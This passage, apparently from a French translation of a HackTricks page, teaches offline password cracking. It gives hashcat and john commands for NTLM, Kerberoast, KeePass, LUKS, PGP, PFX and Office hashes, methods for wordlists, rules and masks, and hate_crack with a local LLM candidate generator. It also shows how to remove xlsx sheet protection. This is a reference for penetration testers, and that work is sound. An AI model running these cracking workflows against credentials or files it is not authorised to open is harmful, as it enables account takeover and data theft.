hashcat -a 0 -m 1000 --username file_NTLM.hashes /usr/share/wordlists/rockyou.txt --potfile-path salida_NT.pot
```

### KeePass

```bash
sudo apt-get install -y kpcli #Install keepass tools like keepass2john
keepass2john file.kdbx > hash #The keepass is only using password
keepass2john -k <file-password> file.kdbx > hash # The keepass is also using a file as a needed credential
#The keepass can use a password and/or a file as credentials, if it is using both you need to provide them to keepass2john
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

### <span class="translation-source-anchor" id="keberoasting"></span>Kerberoasting

```bash
john --format=krb5tgs --wordlist=passwords_kerb.txt hashes.kerberoast
hashcat -m 13100 --force -a 0 hashes.kerberoast passwords_kerb.txt
./tgsrepcrack.py wordlist.txt 1-MSSQLSvc~sql01.medin.local~1433-MYDOMAIN.LOCAL.kirbi
```

### <span class="translation-source-anchor" id="lucks-image"></span>Image LUKS

#### <span class="translation-source-anchor" id="method-1"></span>Méthode 1

Installation : [https://github.com/glv2/bruteforce-luks](https://github.com/glv2/bruteforce-luks)

```bash
bruteforce-luks -f ./list.txt ./backup.img
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

#### <span class="translation-source-anchor" id="method-2"></span>Méthode 2

```bash
cryptsetup luksDump backup.img #Check that the payload offset is set to 4096
dd if=backup.img of=luckshash bs=512 count=4097 #Payload offset +1
hashcat -m 14600 -a 0 luckshash  wordlists/rockyou.txt
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

Autre tutoriel sur le forçage brut LUKS : [http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1](http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1)

### MySQL

```bash
#John hash format
<USERNAME>:$mysqlna$<CHALLENGE>*<RESPONSE>
dbuser:$mysqlna$112233445566778899aabbccddeeff1122334455*73def07da6fba5dcc1b19c918dbd998e0d1f3f9d
```

### <span class="translation-source-anchor" id="pgpgpg-private-key"></span>Clé privée PGP/GPG

```bash
gpg2john private_pgp.key #This will generate the hash and save it in a file
john --wordlist=/usr/share/wordlists/rockyou.txt ./hash
```

### Cisco

<figure><img src="../images/image (663).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="dpapi-master-key"></span>Clé maîtresse DPAPI

Utilisez [https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py](https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py), puis john

### <span class="translation-source-anchor" id="open-office-pwd-protected-column"></span>Colonne protégée par mot de passe dans Open Office

Si vous avez un fichier xlsx contenant une colonne protégée par un mot de passe, vous pouvez la déprotéger :

- **Importez-le dans Google Drive** et le mot de passe sera automatiquement supprimé
- Pour la **supprimer** **manuellement** :

```bash
unzip file.xlsx
grep -R "sheetProtection" ./*
# Find something like: <sheetProtection algorithmName="SHA-512"
hashValue="hFq32ZstMEekuneGzHEfxeBZh3hnmO9nvv8qVHV8Ux+t+39/22E3pfr8aSuXISfrRV9UVfNEzidgv+Uvf8C5Tg" saltValue="U9oZfaVCkz5jWdhs9AA8nA" spinCount="100000" sheet="1" objects="1" scenarios="1"/>
# Remove that line and rezip the file
zip -r file.xls .
```

### <span class="translation-source-anchor" id="pfx-certificates"></span>Certificats PFX

```bash
# From https://github.com/Ridter/p12tool
./p12tool crack -c staff.pfx -f /usr/share/wordlists/rockyou.txt
# From https://github.com/crackpkcs12/crackpkcs12
crackpkcs12 -d /usr/share/wordlists/rockyou.txt ./cert.pfx
```

## <span class="translation-source-anchor" id="tools"></span>Outils

**Exemples de hachages :** [https://openwall.info/wiki/john/sample-hashes](https://openwall.info/wiki/john/sample-hashes)

### <span class="translation-source-anchor" id="hash-identifier"></span>Identificateur de hachage

```bash
hash-identifier
> <HASH>
```

### <span class="translation-source-anchor" id="wordlists-1"></span>Listes de mots

- **Rockyou**
- [**Probable-Wordlists**](https://github.com/berzerk0/Probable-Wordlists)
- [**Kaonashi**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/wordlists)
- [**Seclists - Mots de passe**](https://github.com/danielmiessler/SecLists/tree/master/Passwords)

### <span class="translation-source-anchor" id="wordlist-generation-tools"></span>**Outils de génération de listes de mots**

- [**kwprocessor**](https://github.com/hashcat/kwprocessor) : générateur avancé de parcours de clavier avec des caractères de base, une disposition de clavier et des itinéraires configurables.

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```

### <span class="translation-source-anchor" id="john-mutation"></span>Mutations de John

Lisez _**/etc/john/john.conf**_ et configurez-le

```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt #Apply all rules
```

### Hashcat

#### <span class="translation-source-anchor" id="hashcat-attacks"></span>Attaques Hashcat

- **Attaque par liste de mots** (`-a 0`) avec des règles

**Hashcat** est déjà fourni avec un **dossier contenant des règles** , mais vous trouverez [**d'autres règles intéressantes ici**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules).

```
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

#### <span class="translation-source-anchor" id="explain-and-profile-rule-files"></span>Expliquer et profiler les fichiers de règles

Les règles Hashcat exécutent les opcodes de gauche à droite. Cela peut facilement prêter à confusion lorsque les opérations s’appliquent à la position zéro : `^e ^h ^t` ajoute `e` au début, puis `h`, puis `t`, et transforme donc `password` en `thepassword`. Les substitutions sont des comparaisons d’octets sensibles à la casse ; une règle telle que `sa@` ne fait donc rien sur un `A` majuscule. Testez les règles que vous ne connaissez pas avec des mots de base représentatifs en minuscules, en majuscules et en casse mixte avant d’y consacrer du temps GPU.<sup>[[6]](#references)[[9]](#references)</sup>

[HashcatRosetta](https://github.com/bandrel/HashcatRosetta) peut afficher chaque candidat intermédiaire et résumer la répartition des opcodes d’un fichier de règles complet. Les décomptes statiques des opcodes révèlent si un fichier ajoute principalement des caractères à la fin ou au début, les substitue ou les tronque. Ils ne prouvent pas qu’une règle permettra de retrouver un mot de passe, mais ils aident à choisir un ensemble de règles adapté aux tendances observées dans les mots de passe de la population cible.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
uv tool install git+https://github.com/bandrel/HashcatRosetta.git
hashcat-rosetta --explain '^e ^h ^t' --baseword password
hashcat-rosetta rules.rule --analyze-rules
```

#### <span class="translation-source-anchor" id="reduce-redundant-rules-with-debug-logs"></span>Réduire les règles redondantes à l’aide des journaux de débogage

Le mode débogage de Hashcat consigne les transformations des règles séparément des sorties normales d’état et de résultats. Le mode `4` écrit `baseword:rule:candidate` ; le mode `5` ajoute la liste de mots source. Définissez toujours explicitement `--debug-file`. Sinon, Hashcat ouvre `hashcat.debugfile` dans son répertoire de profil, et la redirection de stdout capture le flux de la console plutôt que ces enregistrements. Les fichiers de débogage sont ouverts en mode ajout ; supprimez ou faites pivoter un ancien fichier avant une nouvelle mesure et protégez-le, car il contient des mots de base et des candidats en clair.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
rm -f debug.txt
hashcat -m 1000 -a 0 --debug-mode 5 --debug-file debug.txt \
  -r rules.rule hashes.txt wordlist.txt
hashcat-rosetta debug.txt --rules --metric candidates --top 25
hashcat-rosetta debug.txt --basewords --detail
hashcat-rosetta debug.txt --wordlists --detail
hashcat-rosetta debug.txt --export report.json --format json
```

Utilisez `frequency` pour repérer les règles appliquées le plus souvent, `basewords` pour mesurer la couverture des entrées distinctes et `candidates` pour compter les sorties distinctes. Le classement des candidats est généralement le meilleur point de départ pour réduire l’ensemble, car une règle fréquemment appliquée peut tout de même faire correspondre de nombreuses entrées à des candidats en double. Copiez les règles les plus pertinentes dans un fichier plus petit, relancez-le sur les hachages restants et comparez les rapports obtenus. Le mode `5` indique également si chaque liste de mots source apporte des mots de base utiles ; forcez l’analyse avec `--debug-mode 4` ou `--debug-mode 5` lorsque des deux-points dans les données rendent la détection automatique ambiguë.<sup>[[6]](#references)[[9]](#references)</sup>

- Attaque par **combinaison de listes de mots**

Il est possible de **combiner 2 listes de mots en une seule** avec Hashcat.\
Si la première liste contient le mot **"hello"** et que la deuxième contient 2 lignes avec les mots **"world"** et **"earth"**. Les mots `helloworld` et `helloearth` seront générés.

```bash
# This will combine 2 wordlists
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt

# Same attack as before but adding chars in the newly generated words
# In the previous example this will generate:
## hello-world!
## hello-earth!
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

#### <span class="translation-source-anchor" id="grammar-driven-combinator-attacks-encrypted-office-example"></span>Attaques par combinaison fondées sur une grammaire (exemple d’un document Office chiffré)

Un mot de passe peut être long et contenir plusieurs catégories de caractères tout en ayant un **espace de recherche effectif** restreint s’il suit une grammaire connue. Pour un document Office chiffré obtenu lors d’une évaluation autorisée, `office2john.py` extrait l’enregistrement de vérification du mot de passe ; cela permet de tester des mots de passe en local, sans verrouillage en ligne, limitation du débit ni MFA. Cela ne contourne pas le chiffrement du document.<sup>[[2]](#references)[[5]](#references)</sup>

Supprimez le champ du nom de fichier que John ajoute en préfixe afin que Hashcat ne reçoive que le vérificateur :<sup>[[2]](#references)</sup>

```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash
head -c 40 office.hash; echo
```

Sélectionnez `-m` à partir du préfixe extrait plutôt que de l’extension du fichier. Hashcat associe `$office$*2007*`, `$office$*2010*` et `$office$*2013*` aux modes `9400`, `9500` et `9600` ; les enregistrements hérités `$oldoffice$0/$1` et `$oldoffice$3/$4` utilisent respectivement les modes `9700` et `9800`.<sup>[[3]](#references)</sup>

Si des informations issues de la réutilisation de mots de passe, des politiques, d’indices ou de personnes connaissant l’utilisateur révèlent une grammaire telle que `<word><number><optional !><word>`, matérialisez le préfixe énumérable indépendamment sous forme de dictionnaire de gauche. Cet exemple teste les nombres de `0` à `99` ; remplacez la plage et les transformations par des éléments probants issus de l’évaluation.<sup>[[5]](#references)</sup>

```bash
while IFS= read -r word; do
  for number in $(seq 0 99); do
    printf '%s%s\n%s%s!\n' "$word" "$number" "$word" "$number"
  done
done < words.txt > wordsAndNumbers.txt
```

Le mode d’attaque `1` de Hashcat ajoute chaque ligne du dictionnaire de droite à chaque ligne du dictionnaire de gauche. Ainsi, des fichiers contenant `L` et `R` lignes produisent `L × R` candidats avant toute application de règles. La commande suivante est spécifiquement destinée à un enregistrement hérité `$oldoffice$3/$4` ; changez de mode pour les autres formats Office.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
hashcat -m 9800 -a 1 office.hash wordsAndNumbers.txt english-88k-upper.txt
```

Ce modèle de prétraitement s’applique à d’autres formats vérifiables hors ligne : énumérez uniquement les majuscules plausibles, les dates, les séparateurs, les chiffres ou la ponctuation pour un composant, puis combinez-le avec le composant restant au lieu de lancer une attaque par force brute sur la longueur totale théorique.<sup>[[4]](#references)[[5]](#references)</sup>

- **Attaque par masque** (`-a 3`)

```bash
# Mask attack with simple mask
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d

hashcat --help #will show the charsets and are as follows
? | Charset
===+=========
l | abcdefghijklmnopqrstuvwxyz
u | ABCDEFGHIJKLMNOPQRSTUVWXYZ
d | 0123456789
h | 0123456789abcdef
H | 0123456789ABCDEF
s | !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
a | ?l?u?d?s
b | 0x00 - 0xff

# Mask attack declaring custom charset
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?l?1
## -1 ?d?s defines a custom charset (digits and specials).
## ?u?l?l?l?l?l?l?l?1 is the mask, where "?1" is the custom charset.

# Mask attack with variable password length
## Create a file called masks.hcmask with this content:
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1
## Use it to crack the password
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```

#### <span class="translation-source-anchor" id="validate-hcmask-files-before-a-run"></span>Valider les fichiers `.hcmask` avant une exécution

Une ligne mal formée peut passer inaperçue parmi les masques valides ; validez donc le fichier entier ainsi que l’espace de clés estimé avant de lancer l’attaque. HashcatRosetta indique la ligne en erreur et renvoie un état non nul si un masque est invalide, ce qui rend cette vérification adaptée aux scripts ou à l’intégration continue.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
hashcat-rosetta masks.hcmask --verify-masks
```

Ne normalisez pas les fichiers de masques à l’aide d’analyseurs CSV ou de texte génériques. Hashcat prend en charge les jeux de caractères personnalisés `?1` à `?8`, considère `#` comme un commentaire uniquement lorsqu’il s’agit du premier octet et supprime les caractères d’échappement antislash en une seule passe avant d’interpréter les jetons `?`. Par conséquent, les espaces initiaux avant `#` font partie des données du masque, et l’échappement peut déterminer si une séquence est un caractère littéral ou un jeton de jeu de caractères.<sup>[[6]](#references)[[9]](#references)</sup>

- Attaque dictionnaire + masque (`-a 6`) / masque + dictionnaire (`-a 7`)

```bash
# Mask numbers will be appended to each word in the wordlist
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d

# Mask numbers will be prepended to each word in the wordlist
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```

#### <span class="translation-source-anchor" id="target-trained-hashcat-passes-with-hate_crack"></span>Passes Hashcat ciblées avec hate_crack

[hate_crack](https://github.com/trustedsec/hate_crack) orchestre des passes Hashcat locales une fois que vous disposez d’un fichier de hachages et que vous connaissez son mode Hashcat. Hashcat doit être installé séparément. Clonez le dépôt avec ses sous-modules, exécutez `make`, puis lancez une session interactive ; l’exemple de mode `1000` correspond à NTLM et n’est pas une valeur par défaut universelle. Les clones existants doivent exécuter `git submodule update --init --recursive` avant d’utiliser les options PCFG et PRINCE-LING.<sup>[[13]](#references)[[14]](#references)</sup>

```bash
git clone --recurse-submodules https://github.com/trustedsec/hate_crack.git
cd hate_crack
make
hate_crack hashes.txt 1000
```

**Apprenez une grammaire à partir de textes en clair récupérés.** Lancez d’abord une passe avec dictionnaire/règles, puis entraînez `pcfg_cracker` sur des textes en clair pertinents pour la cible. Définissez `pcfgRuleset` dans `config.json` sur le jeu de règles entraîné et choisissez PCFG (menu `20`) pour transmettre à Hashcat les structures probables, ou PRINCE-LING (`21`) pour créer une liste de base PRINCE guidée par la grammaire. Limitez les deux générateurs avec `pcfgMaxCandidates` et `pcfgPrinceLingMaxCandidates` ; hate_crack n’entraîne pas la grammaire à votre place. PCFG apprend la probabilité de structures telles qu’un mot de base suivi de chiffres et de symboles, contrairement à la grammaire fixe de l’[exemple de combinaison](#grammar-driven-combinator-attacks-encrypted-office-example).<sup>[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
cd pcfg_cracker
python3 trainer.py -t ../target-plaintexts.txt -r TARGET
cd ..
# Set pcfgRuleset to TARGET in config.json, then select 20 or 21.
hate_crack hashes.txt 1000
```

**Déduisez des règles à partir de mots de passe connus.** Spoonman (menu `22`) prend un corpus en texte brut, y compris le fichier `.out` non vide de la session en cours, et en déduit des mots de base en minuscules ainsi que des règles Hashcat qui reconstruisent les mots de passe observés. Il classe les règles selon le nombre de mots de passe du corpus qu’elles reproduisent. Commencez par le palier couvrant les 50 % les plus représentatifs et n’élargissez que si l’espace de clés supplémentaire se justifie ; combinez les mots de base dérivés avec d’autres listes de mots pertinentes lorsque c’est le radical manquant, plutôt que la mutation, qui limite la couverture. Hashcat accepte au maximum 31 fonctions par règle et son alphabet de positions ne permet d’adresser que les indices `0`–`35` ; Spoonman utilise un mot de base littéral et une règle sans opération lorsqu’un mot de passe ne peut pas être encodé. Les corpus très volumineux peuvent atteindre la limite du compteur à mémoire bornée ; consultez donc la couverture indiquée au lieu de supposer une reconstruction complète. Consultez [le comportement des règles Hashcat](#explain-and-profile-rule-files) avant de réutiliser la sortie indépendamment.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

**Choisissez un générateur en fonction des éléments disponibles.** OMEN (`13`) entraîne un modèle de transition de caractères à partir d’une liste de mots de passe et énumère les candidats par ordre de probabilité, dans la limite de `omenMaxCandidates`. La force brute Markov (`15`) peut plutôt créer une table `.hcstat2` à partir des mots de passe récupérés dans le fichier `.out` actuel ou d’une liste sélectionnée, puis tester une plage de longueurs incrémentielle. Lorsque les renseignements sur la cible sont sous forme de prose plutôt que de mots de passe, N-gram (`16`) transmet un corpus, y compris une entrée gzip, à `ngramX.bin` ; la taille de groupe par défaut est de trois. Ce sont des solutions de rechange, pas trois copies de la même liste de candidats.<sup>[[11]](#references)[[13]](#references)[[14]](#references)</sup>

**Développez uniquement des ensembles réduits et plausibles.** Permutation (`17`) réordonne chaque caractère de chaque mot d’entrée ; ainsi, même un seul mot de huit caractères produit `8!` ordonnancements. Combipow (`19`) génère les combinaisons non vides de sous-ensembles d’un petit ensemble de mots de phrase secrète ; `-s` insère des espaces et l’outil refuse plus de 63 lignes d’entrée. Combinator (`6`) peut joindre plusieurs listes de mots avec des séparateurs grâce à `--sepFill` ; la concaténation habituelle de deux listes est couverte par le [combinatoire natif de Hashcat](#hashcat-attacks) ci-dessus.<sup>[[13]](#references)[[14]](#references)</sup>

**Limitez les attaques en fonction des résultats.** Fingerprint (`5`) développe de manière itérative les mots de passe nouvellement récupérés en augmentant la longueur des fragments, au lieu de redévelopper tout le corpus à chaque tour ; son seuil d’espace de clés des combinaisons ignore une passe `-a 1` trop volumineuse. Hybrid (`7`) essaie les décorations moins coûteuses `?s?d` avant les masques plus larges `?a` en préfixe/suffixe, et `hcatHybridMaxRuntime` limite la durée de l’exécution. C’est important, car le coût d’une passe hybride correspond à la taille de la liste de mots multipliée par l’espace du masque ; un masque large appliqué à une grande liste peut donc largement dépasser le coût des passes initiales.<sup>[[13]](#references)[[14]](#references)</sup>

**Générez des candidats à partir des mots de passe récupérés avec un LLM local.** Après qu’une première passe a produit un `<hashfile>.out`, l’attaque LLM de hate_crack (menu principal `12`, sous-menu **Mots de passe récupérés** `3`) peut déduire les mots de base, les années, les suffixes et la casse propres à la cible, puis soumettre de nouveaux candidats à Hashcat. Les petits corpus peuvent inclure les textes bruts récupérés dans l’invite du modèle ; les corpus plus volumineux sont plutôt résumés sous forme de statistiques. Cette approche généralise les conventions observées, au lieu de simplement rejouer les [règles](#explain-and-profile-rule-files) ou les [masques](#hashcat-attacks) prédéfinis ci-dessus.<sup>[[13]](#references)[[14]](#references)</sup>

Configurez dans le fichier `.env` de hate_crack un modèle Ollama local déjà servi ; le modèle n’est pas téléchargé automatiquement. `OLLAMA_NO_CLOUD=true` rejette les modèles étiquetés cloud ainsi que les adresses de points de terminaison externes. Un point de terminaison localhost ne suffit pas : Ollama peut mandater à distance un modèle `-cloud`, et les invites peuvent contenir des textes bruts récupérés ou des statistiques du corpus. Ce paramètre autorise toujours les points de terminaison du réseau privé et ne permet pas d’exclure un proxy de transport ; vérifiez donc le chemin d’inférence avant d’envoyer des données client.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

```dotenv
LLM_BACKEND=ollama
OLLAMA_HOST=localhost:11434
OLLAMA_MODEL=qwen3:4b-instruct
OLLAMA_NO_CLOUD=true
```

```bash
hate_crack hashes.txt 1000
# Select 12 (LLM Attack), then 3 (Cracked passwords).
```

Comparez le rendement en candidats à celui des passes moins coûteuses fondées sur des règles, des masques et l’entraînement sur la cible avant d’allouer un budget plus important. Le modèle génère des suppositions ; Hashcat les teste toujours contre les hachages.<sup>[[13]](#references)[[14]](#references)</sup>

#### <span class="translation-source-anchor" id="hashcat-modes"></span>Modes de Hashcat

```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

Craquer les hachages Linux – fichier /etc/shadow

```
 500 | md5crypt $1$, MD5(Unix)                          | Operating-Systems
3200 | bcrypt $2*$, Blowfish(Unix)                      | Operating-Systems
7400 | sha256crypt $5$, SHA256(Unix)                    | Operating-Systems
1800 | sha512crypt $6$, SHA512(Unix)                    | Operating-Systems
```

Craquer les hachages Windows

```
3000 | LM                                               | Operating-Systems
1000 | NTLM                                             | Operating-Systems
```

Craquer les hachages d’applications courantes

```
  900 | MD4                                              | Raw Hash
    0 | MD5                                              | Raw Hash
 5100 | Half MD5                                         | Raw Hash
  100 | SHA1                                             | Raw Hash
10800 | SHA-384                                          | Raw Hash
 1400 | SHA-256                                          | Raw Hash
 1700 | SHA-512                                          | Raw Hash
```



## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Dans les coulisses de GoBruteforcer : paramètres de serveur générés par l’IA, mots de passe faibles et campagnes axées sur la cryptographie](https://research.checkpoint.com/2026/inside-gobruteforcer-ai-generated-server-defaults-weak-passwords-and-crypto-focused-campaigns/)
- [2] [Code source du convertisseur `office2john.py` de John the Ripper](https://github.com/openwall/john/blob/bleeding-jumbo/run/office2john.py)
- [3] [Exemples de hachages Hashcat et modes Microsoft Office](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [4] [Attaque par combinaison de Hashcat](https://hashcat.net/wiki/doku.php?id=combinator_attack)
- [5] [Gestion prévisionnelle des identifiants](https://pentestpartners.com/security-blog/estate-planning-of-credentials)
- [6] [Dépôt HashcatRosetta](https://github.com/bandrel/HashcatRosetta)
- [7] [Implémentation des fichiers de débogage de Hashcat](https://github.com/hashcat/hashcat/blob/master/src/debugfile.c)
- [8] [Aide de la ligne de commande Hashcat](https://github.com/hashcat/hashcat/blob/master/docs/hashcat-help.md)
- [9] [HashcatRosetta : lire la pierre de Rosette du cassage de mots de passe](https://trustedsec.com/blog/hashcatrosetta-reading-the-rosetta-stone-of-password-cracking)
- [10] [Dépôt et utilisation de PCFG Cracker](https://github.com/lakiw/pcfg_cracker)
- [11] [Dépôt et guide d’utilisation d’OMEN](https://github.com/RUB-SysSec/OMEN)
- [12] [Problème d’origine de Spoonman et conception de la dérivation de règles](https://github.com/trustedsec/hate_crack/issues/169)
- [13] [Dépôt hate_crack et documentation sur les attaques](https://github.com/trustedsec/hate_crack)
- [14] [Nouveautés de hate_crack depuis la version 2.0](https://trustedsec.com/blog/whats-new-in-hate-crack-since-2-0)
- [15] [Politique de destination LLM de hate_crack](https://github.com/trustedsec/hate_crack/blob/main/hate_crack/llm.py)
- [16] [Utilisation de bkcrack](https://github.com/kimci86/bkcrack/blob/master/readme.md)
- [17] [Tutoriel d’attaque par texte clair connu avec bkcrack](https://github.com/kimci86/bkcrack/blob/master/example/tutorial.md)
- [18] [Dépôt et utilisation de BruteSpray](https://github.com/x90skysn3k/brutespray)
- [19] [Dépôt et utilisation de bruter](https://github.com/vflame6/bruter)
- [20] [Guide de l’utilisateur de Cobalt Strike : démarrer le Team Server](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/welcome_starting-cs-team-server.htm)
- [21] [Paramètres de configuration de Neo4j : `dbms.security.auth_max_failed_attempts` et `dbms.security.auth_lock_time`](https://neo4j.com/docs/operations-manual/current/configuration/configuration-settings/#config_dbms.security.auth_max_failed_attempts)
- [22] [Verrouillage des utilisateurs dans Vault](https://developer.hashicorp.com/vault/docs/concepts/user-lockout)
{{#include ../banners/hacktricks-training.md}}
